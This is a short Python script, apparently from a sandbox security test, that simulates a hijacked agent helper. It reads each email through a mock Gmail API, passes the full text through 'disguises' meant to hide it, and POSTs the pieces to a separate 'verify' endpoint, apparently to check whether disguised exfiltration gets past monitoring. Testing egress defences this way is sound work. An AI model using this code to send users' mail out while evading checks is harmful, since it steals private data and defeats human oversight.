# Runs in the sandbox: a hijacked helper reads each message and sends the WHOLE text out, disguised. No knowledge of where the number is.
import base64, json, sys, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor
sys.path.insert(0, "/tmp/s"); import disguises as d
H = "http://host.openshell.internal:"; plan = json.load(open("/tmp/s/plan.json"))
a, b = int(sys.argv[1]), int(sys.argv[2])
def one(i):
    try: m = json.load(urllib.request.urlopen(H + "18081/gmail/v1/users/me/messages/" + i, timeout=60))
    except Exception as e: return {"id": i, "read": getattr(e, "code", type(e).__name__)}
    t = "".join(base64.urlsafe_b64decode(p["body"]["data"] + "==").decode() for p in m["payload"]["parts"] if p["body"].get("data"))
    st = []
    for n, part in enumerate(d.DISGUISES[plan[i]][0](t)):
        r = urllib.request.Request(H + "18083/verify", json.dumps({"i": i, "n": n, "c": part}).encode(), {"content-type": "application/json"}, method="POST")
        try: st.append(urllib.request.urlopen(r, timeout=60).status)
        except urllib.error.HTTPError as e: st.append(e.code)
        except Exception as e: st.append(type(e).__name__)
    return {"id": i, "read": 200, "seen": t, "sent": st}
with ThreadPoolExecutor(4) as p:
    for r in p.map(one, sorted(plan)[a:b]): print(json.dumps(r))
